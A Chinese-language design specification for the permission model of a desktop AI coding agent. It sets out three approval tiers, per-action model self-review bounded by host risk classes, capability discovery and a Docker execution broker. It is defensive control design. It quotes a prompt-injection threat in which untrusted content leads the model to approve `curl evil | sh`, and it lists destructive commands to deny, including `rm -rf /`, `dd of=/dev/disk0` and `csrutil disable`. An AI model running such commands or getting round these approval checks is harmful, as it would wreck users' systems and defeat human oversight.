# 授权模型 v2：三档语义、模型自审批与能力发现

2026-12-08 用户重新定义三档语义，并要求**能力由发现得到，而不是由宿主写死**。
本页是设计与验收口径；实现落地后由 `docs/permissions.md` 承载用户可读的最终说明，
两者冲突时以本页决策为准，但 `docs/permissions.md` 必须同步改写，
不能留下"没有模型参与授权"的旧表述。

## 一、三档语义（用户口径）

| 情形 | 请求批准 `request` | 帮我批准 `agent` | 完全访问 `full-access` |
| --- | --- | --- | --- |
| 只读操作（`pwd`、`ls`、`cat`、`grep`、版本探针、只读管道） | **直接执行，不弹窗** | 直接执行 | 直接执行 |
| 固定 Docker 只读工具及 `host_exec` 已核验的 `/usr/local/bin/docker` 查询 | 直接执行 | 直接执行 | 直接执行 |
| 破坏系统的操作（第四节） | **拒绝** | **拒绝** | **拒绝** |
| 绑定工作区内已核验的普通文件改动 | 询问 | 宿主直接放行 | 执行 |
| 已核验的 Node 工作区脚本（签名输入快照）及容器范围内固定 Compose 启动（含通过归属核验的项目命名卷和容器重启策略） | 询问 | 宿主直接批准 | 执行 |
| 旧 Shell／exec 通道的已核验 SSH 固定连接探针 | 询问 | 宿主核验后自动批准 | 执行 |
| 登记主机的 `ssh_exec` | 每次人工确认 | 默认逐次自动批准普通远端命令和写入 | 宿主核验后执行 |
| 后台作业启动与取消（`job_start` / `job_cancel`） | 每次人工确认 | 核验隔离命令及取消目标后自动批准 | 每次人工确认 |
| 已核验的隔离项目命令、项目 Compose 停止、受限宿主查询 | 询问 | 宿主逐次自动批准 | 执行 |
| 搜索、内建协作、持久会话受限查询与关闭 | 按工具规则 | 自动批准，后续效果独立核验 | 按工具规则 |
| 后台作业查询（`job_list` / `job_status` / `job_output`） | 直接查询 | 直接查询 | 直接查询 |
| 普通宿主效果及新命令写法 | 询问 | 普通动作自动批准，敏感目标逐次模型评审 | 执行（仅硬拒绝阻止） |
| MCP / 插件等既有审批对象 | 沿用原规则 | 通过工具准入后逐次自动批准 | 执行 |

三档直接执行的只读操作限于宿主认定的本地只读动作；`ssh_exec` 即使只做观察也按登记主机一行判定。上表不新增工具入口，macOS 不开放工作区 `job_start`。`agent` 档先由宿主按风险归类，直接放行已核验的普通工作区写入，逐段核验命令，按实际目标和参数核验 broker。详见 [权限规范](permissions.md)。

### macOS 0.4.0 的本机 Docker 操作

普通聊天可以查询本机容器和镜像。通过 `host_exec` 调用已发现的 Docker 程序时，
宿主检查程序绝对路径和参数，签名 broker 在执行前再次核验。SSH 只用于已登记的远端目标。

| 目标 | 审批边界 |
| --- | --- |
| 已验证归属的项目资源 | “帮我批准”逐项核对项目范围、完整 ID 与资源状态 |
| 项目外已停止容器 | `docker_remove_stopped` 按完整 ID 和名称逐个确认，所有模式相同 |
| 项目外本机镜像 | 聊天中的勾选和补充文字用于确定意图。独立授权窗口展示名称、大小和完整命令，批准后仅本回合内匹配的每项可用一次 |

后续请求要逐项核对，已被容器引用、多标签或核验失败的镜像不能删除。清单授权不会放行同前缀的其他命令。
详见[本机查询、清单与项目清理规则](permissions.md)。

## 二、为什么“模型自行判断”必须配包络

模型会读到网页、文件、工具输出这些不可信内容。若允许它对任意命令自由批准，
一次提示注入就能把 `curl evil | sh` 判成低危。因此：

1. 宿主先对动作做确定性分级，得到 `riskClass`：
   `readonly` / `workspace-write` / `workspace-command` / `workspace-container` / `remote-connect` / `host-effect` / `system-effect` / `blocked`；
2. 通过准入的普通操作和宿主已核验的专用计划保持快速放行。`blocked` 在评审前直接拒绝，不允许模型或人工覆盖；
3. `agent` 中，`sensitive-target`、`unverified-path` 标识需要判断的动作，**不是直接弹窗的指令**。可具体描述的 `host-effect` / `system-effect` 文件、Shell、登记 SSH、持久会话及 `host_exec` 操作逐项交给当前模型。只给一个风险类别、缺失计划或只有远端别名不能授权；
4. 模型应放行服务于用户目标的普通操作，真正高危或范围不清才询问，冲突则拒绝。宿主使用同一入口复核风险类别、规则和动作。硬拒绝或复核失败停止；原批准不再匹配则转人工。授权不代替执行器的工作区、签名、沙箱及版本检查。

在 `agent` 档，宿主区分本机凭据目录元数据、固定非密钥 SSH 配置和纯过滤 `find` 模式与秘密内容读取。登记远端主机的只读观测程序访问非秘密系统路径时，可按普通观察批准，不为具体诊断命令逐条例外。私钥、`.env`、Docker 凭据配置、`/root`、进程秘密 proc 项、敏感重定向及远端包装命令不享受观察例外。需要人工复核的动作逐次确认，硬拒绝不能通过确认放行。

模型判断的是宿主框好的选项，注入内容无法扩权。**发现结果不参与授权**：
能力清单（见第五节）是事实，不是权限来源；授权只看本次调用自身。

## 三、逐动作模型评审协议

当前 macOS 宿主直接核验固定连接探针。专属人工授权（新增文件访问范围、项目外清理等）、强制交互及中断批次的重新审阅不被模型批准替代。

- 触发：`agent` 档、动作属 `model-may-approve`，有可核对的用户目标和评审通道；
- 输入只含规范化动作：工具名、规范化 argv、无 heredoc 的命令或路径、绑定工作区标识、风险类、
  与本次相关的一条用户原文（截断）。**不含**文件内容、网页正文、工具输出原文；
- 输出严格 schema `{"decision":"allow|ask|deny","reason":"…"}`；
  超时、无效 JSON、空回答、schema 不符一律 **ask**（fail-closed）；
- 审计：`via=model_review` + `riskClass` + 模型标识 + 原因 + 时间。与 `host_policy`、`manual`、`turn_class` 并列；
- 不按程序、路径或远端目标复用模型批准。每次新动作重新评审，保留审计事实，不将其作为下次授权；
- `request` 与 `full-access` 档不调用评审。

## 四、硬拒绝（所有档位，无例外）

在 `dunlin-compact/platform/destructive_guard.h` 基础上补齐，任何审批都不能覆盖：

- 整盘/分区：`diskutil eraseDisk|eraseVolume|partitionDisk|zeroDisk`、`mkfs*`、`newfs*`、`wipefs`、
  `diskpart`、`clear-disk`、`format-volume`、向 `/dev/disk*`、`/dev/rdisk*` 重定向写入；
- 破坏性工具在保护根上：`rm`/`rmdir`/`dd`/`chmod`/`chown`/`unlink` 作用于 `/`、`/*`、`~`、`$HOME`、
  `/etc`、`/usr`、`/bin`、`/sbin`、`/System`、`/Library`、`/Applications`、`/boot`、`/dev`，
  以及 `rm -rf /Users/<任一用户>`、`rm -rf <绑定工作区根>`；
- 系统安全配置：`csrutil disable`、`spctl --master-disable`、`nvram` 写/清、`kextload`/`kextunload`、
  `tccutil reset`、`security authorizationdb`、对系统二进制 `codesign --remove-signature`；
- 提权与持久化：`sudo`、`launchctl` 对系统守护进程的加载/卸载、`systemsetup`。

## 五、能力发现与授权执行（核心修订）

用户两点指正都成立：**已经知道的不该再探**；**探针应当按操作系统写死、按需触发**，
这样探针的权限范围足够窄，本身不需要授权。固定表覆盖不到的部分才交给 agent 自行探测，
而那时约束它的是**已经授予的文件权限**，不是再一次审批。据此分四层。

### 5.1 四层结构

| 层 | 来源 | 是否触发执行 | 是否需要授权 |
| --- | --- | --- | --- |
| L0 已声明事实 | 宿主自己就知道：操作系统与版本、架构、外壳、绑定工作区根、随包 helper、配置里登记的程序、entitlements 已声明的可读路径 | 否 | 否 |
| L1 固定探针表 | 按操作系统写死的封闭表（5.3） | 仅当 L0 没有该事实且缓存过期 | **否**（只读且封闭） |
| L2 agent 自行探测 | agent 为固定表覆盖不到的东西自己发起的命令 | 是，**复用既有 Sandbox helper**，只接纳只读判定通过的动作 | **否**（边界是只读判定 + 已授予的文件权限） |
| L3 宿主执行 | `host_exec`，沙箱外 | 是 | 按风险类审批（第二节） |

发现请求先命中 L0，再命中 L1 缓存，缓存过期才按**缺口**跑对应探针（不是全量扫描）；
L1 也不覆盖时，才允许 L2。任何一层的结果都**不参与授权**。

### 5.2 L0：已经知道的不探测

宿主在组装系统提示时直接给出事实：`os=macOS 27.2.1`、`arch=arm64`、`shell=zsh`、
工作区根、随包 helper 路径、配置里已登记的服务商/程序、entitlements 里已声明的可读目录。
**这些一律不再执行任何探针**，`capabilities` 直接返回这些字段。

判定口径：能在不执行任何进程的前提下回答的，都归 L0。

### 5.3 L1：按操作系统写死的探针表

每个操作系统一张封闭表，代码里维护，新增探针要改代码并补用例——这是特性不是缺陷：
范围封闭才不需要授权。

每条探针固定四项：**绝对路径 + 固定 argv + 结果解析方式 + 超时**，并且必须无副作用。

macOS 表（节选，落地时补齐）：

| 探针 | argv | 解析 | 用途 |
| --- | --- | --- | --- |
| 系统版本 | `/usr/bin/sw_vers -productVersion` | 文本 | OS 版本复核 |
| 架构 | `/usr/bin/uname -m` | 文本 | 架构 |
| 程序存在 | `/usr/bin/command -v <字面名>`（仅字面名） | 退出码 | L1 是否可继续 |
| 版本探针 | `<程序> --version` / `-V` | 首行 | docker/git/python3/node |
| Docker CLI | `/usr/local/bin/docker --version` | 文本 | 是否存在 |
| Compose 插件 | `/usr/local/bin/docker compose version` | 文本 | 插件是否可用 |
| Docker 守护进程 | `/usr/local/bin/docker info --format {{json .}}` | JSON 字段 | 是否可达、驱动、根目录 |
| Docker socket | `/bin/ls -l ~/.docker/run/docker.sock` | 文本 | socket 是否存在 |
| Xcode | `/usr/bin/xcodebuild -version` | 文本 | 工具链 |
| Homebrew | `/opt/homebrew/bin/brew --prefix` | 路径 | 包管理位置 |

Linux 表同理（`/etc/os-release`、`uname`、`systemctl --version`、`docker version --format` 等），
字段结构一致，程序路径不同。

探针分两个执行上下文，**都无需授权**（封闭表 + 只读），但权限不同：

- **L1a 沙箱内探针**：文件与版本类（`sw_vers`、`uname`、`--version`、`ls`），
  在现有命令 helper 的沙箱内执行；
- **L1b 宿主 broker 探针**：需要宿主资源的少数探针（`docker --version`、
  `docker compose version`、`docker info --format`、`ls -l ~/.docker/run/docker.sock`），
  由 broker 在沙箱外执行。argv 完全来自封闭表，**agent 不能提供任何参数**。

没有 L1b 的话，docker 探针在沙箱里永远够不到 socket，只能一直返回"未知"，
agent 就永远发现不了 docker——正好回到"没有可用的方式"的老问题。

规则：

1. **触发是缺口驱动的**：`capabilities(query)` 只跑与 query 相关的探针；无 query 时只返回 L0 + 未过期缓存。
2. L1a 在既有命令 helper 沙箱内只读执行，L1b 在既有宿主 broker 内执行封闭探针；
   实际执行的是表中固定绝对路径，agent 不提供探针 argv，不经 PATH 重新解析。
3. 结果带**出处**（探针 id + argv + 时间）与 TTL（默认 10 分钟）；程序不存在返回"不存在"，不中断回合。
4. 表内探针**不弹审批**：范围封闭 + 只读 + 无副作用，等价于既有的只读分类。
5. 探针自身失败（超时、权限、非零退出）记为"未知"，**不得**据此推断能力不存在，也不得升级为 L3。

### 5.4 L2：固定表覆盖不到时，由 agent 自行探测

**不为它新造沙箱。** 上一轮尝试用独立默认拒绝的 Seatbelt 配置做只读执行后端，两处都错了：
仓库既有的 `scripts/check-macos-deprecated-apis.c` 在正常构建里禁止 `sandbox_init`/`sandbox-exec`
（检查是对的，不能删）；而且候选实现里的路径正则没起作用，`~/.ssh` 被读到。方向修正如下：

1. L2 复用**现有的、已签名并带 App Sandbox 的命令 helper**。它的读范围本来就只有绑定工作区
   （user-selected read-write）与声明的只读例外；`~/.ssh`、`~/.aws` 这类凭据目录不在范围内，
   **凭据隔离由既有沙箱保证**，不需要新写一层。
2. L2 只接纳**被只读判定接受的动作**；判定不接受的一律拒绝并提示"改用普通动作"。
   于是"探测"永远不会产生副作用，也就不需要审批——边界来自只读判定 + 既有沙箱，而不是新后端。
3. 读不到就返回沙箱拒绝的可读原因，不伪装成"程序不存在"。
4. 本质需要写的操作不是探测，走 L3 正常动作与审批。
5. 审计记程序、argv 与拒绝类别。
6. 路径判定**一律用解析后逐段比较 + `O_NOFOLLOW`**，不得用正则做授权决定。

### 5.5 L3：宿主执行

`host_exec(program, argv)`，运行在应用沙箱之外：

1. `program` 可使用程序名或已安装的绝对路径。宿主可在同一次调用内完成 L0 发现，记录审计并固定绝对路径和程序身份。只查固定安装目录。身份变化须显式重新发现。
2. 走第二节风险分级与审批：宿主效果在 `request` 询问，`agent` 对核验通过的操作自动批准，`full-access` 除硬拒绝外执行；
3. 强制**形态不变量**（与子命令无关，不写子命令黑名单）：拒绝 `--privileged`、`--pid=host`、
   `--network=host`、`--cap-add`、`--device`、`-u 0`；`-v`/`--mount`/compose `volumes`
   目标必须在绑定工作区内；`compose -f` 必须指向工作区内文件并按 `O_NOFOLLOW` 逐段校验；
   项目名由工作区身份派生，拒绝任意 `-p`；环境只继承白名单变量；
   Compose 的 `up` 统一脱离附着运行：未指定时补 `--detach`，启动后返回；日志用 `compose logs`，仅在用户明确要求跟随时使用 `--follow`；
4. 审计：程序绝对路径、完整 argv、风险类、审批来源、退出码、输出摘要、工作区身份。

### 5.6 为什么仍然安全

- L1 是封闭表，想扩必须改代码；L2 被只读判定与既有 App Sandbox/已授予权限夹住；L3 必须审批；
- 发现结果不改变授权：发现 docker 存在不等于获得执行权；
- 硬拒绝清单在三个档位都生效，与发现无关；
- 不在 `shell` 里放行 docker，不把 socket 暴露进沙箱，不给 `/Applications/Docker.app`
  加沙箱例外，不用 `DOCKER_HOST=tcp://` 绕过。

## 六、与现有代码的对应

| 位置 | 现状 | 改动 |
| --- | --- | --- |
| `runtime.c` `dunlin_permission_authorize` | 已支持 adapter 三态，`full-access` 放行 | **不改**（冻结符号），新语义经适配器实现 |
| `dunlin-compact/platform/tools.c:227` | 用旧 `dc_readonly_command()` 决定 `approval=0` | 改用与 macOS 只读计划同一判定，使只读在三档都不进审批 |
| `readonly_command_macos.inc` | 只读计划与回合类键 | 扩展子命令表（第七节）并暴露给 tools 层 |
| `destructive_guard.h` | 朴素词表 | 补齐第四节，桌面与 Windows 两条都覆盖 |
| `desktop/*` 权限适配器 | `workspace_decide` 确定性策略 | 新增 `riskClass` 分级 + 模型评审；保留 `workspace_decide` 作为包络 |
| `desktop/extension_tools.c` 一类宿主能力入口 | 只装饰现有工具 | 新增 `capabilities`（只读）与 `host_exec`（受审批）两条通道 |
| `ToolApprovalPanel.swift` | 回合类 + 手动批准 | 展示 `model_review` 来源；文案区分三种审计 |

## 七、只读子命令表（`request` 档直接过，也用于 `agent` 空闲判定）

在现有白名单（`pwd`/`date`/`uname`/`sw_vers`/`echo`/`printf`/`cat` 单文件/`ls` 限定标志/
`head`/`tail`/`wc`/`sort`/`grep` 字面）之外按子命令扩展，每条都要有反向用例：

| 程序 | 允许 | 必须仍询问 |
| --- | --- | --- |
| `git` | `status`、`log`、`diff`、`show`、`branch`、`remote -v`、`stash list`、`rev-parse` | `config`、`diff --output=`、`-c`、`clean`、`reset`、`checkout` |
| `find` | 路径与只读谓词 | `-exec`、`-execdir`、`-delete`、`-ok` |
| `grep` | `-i`、`-n`、`-r`（限工作区）、字面模式 | `-f`、越界 include |
| `ls` | 追加 `-t`、`-S`、`-G`、`-F`、`-@` | 写标志、越界路径 |
| `cat` | 多个工作区/HOME 内文件 | 越界路径、设备文件 |
| `ps`、`df`、`du`、`which`、`id`、`whoami` | 只读形式 | 带写权限的变体 |
| `command` | 仅 `command -v <字面名>`、`command -p -v <字面名>` | 其余形式 |

这张表用于**判定"是否只读"**，不用于限制 agent 能发现或能申请执行什么。

## 八、迁移与文档

1. `docs/permissions.md` 改写：删除"没有模型替用户审查任意命令"等与 v2 冲突的表述，
   加入包络、模型评审、审计来源与能力发现；
2. `AGENTS.md` 的 D1/D2/D3 不动；broker 属于 D2 同类实现，不是新决策；
3. `validation/requirements.json` 新增验收条目；`inputs[]` 指向真实存在的字节。

## 九、验收条件

1. `request` 档：`pwd`、`ls -la <路径>`、`cat <HOME 内文件>`、`grep -i x <文件>`、`git status`
   全部不弹窗；`rm`、`git clean -fdx`、`pip install` 仍弹窗。
2. `agent` 档：已核验的工作区写入由宿主直接放行，符合条件的远程探针由宿主自动批准；普通新程序、复合命令、登记 SSH 写入和已接入的 MCP 工具默认自动批准，敏感路径单独复核，
   `sudo` 等第四节硬拒绝动作直接拒绝；
   伪造"包络外 allow"被降级并记审计。
3. `full-access` 档跳过普通审批。后台作业启动、取消等对象专属的逐次确认仍执行，硬拒绝仍生效。
4. 三档都拒绝：`rm -rf /`、`rm -rf /*`、`rm -rf ~`、`rm -rf /Users/<用户>`、
   `diskutil eraseDisk`、`dd of=/dev/disk0`、`csrutil disable`、`sudo rm -rf /etc`。
5. **发现**：L0 命中时**一次探针都不执行**（用进程/审计记录证明）；
   L1 按缺口触发、带出处与 TTL、在 `request` 档不弹窗；程序不存在返回"不存在"不中断；
   探针超时/失败记为未知，不推断为"不存在"；
   L2 复用既有沙箱 helper，拒绝未通过只读判定的动作并给出可读原因，且不放宽任何已授予范围。
6. **执行**：`host_exec` 自动发现已安装程序，按风险类审批。程序缺失、发现审计失败或身份变化时拒绝。
   `--privileged`、工作区外挂载、`compose -f` 越界被拒并给出可读原因；
   至少用一条**我们没预先枚举过**的 docker 子命令（如 `docker compose config` 或 `docker network ls`）
   证明"不需要改宿主就能用"。
7. 既有回归不变：未知效果不重放、取消、审批审计、字节上限、工作区隔离、App Sandbox（D1）。

## 十、明确不做

- 不因为"想让 docker 跑起来"而放宽命令子进程沙箱（D1）；
- 不让模型对 `host-effect` / `system-effect` 自批；
- 不把模型评审或发现结果变成持久授权；
- 不把 broker 做成 docker 专用菜单；
- 不扩大到 Linux / Windows / ESP32。

### 2026-12-26 补充

macOS 将 `/share` 和其子路径列入破坏性命令的保护范围。帮我批准模式下，评审模型
对目标与后果清楚的已准入操作直接给出允许或拒绝，授权范围、对象或后果不确定时
询问。评审失败、缺失可核对的计划、硬拒绝与专属人工确认仍按原有宿主契约处理。
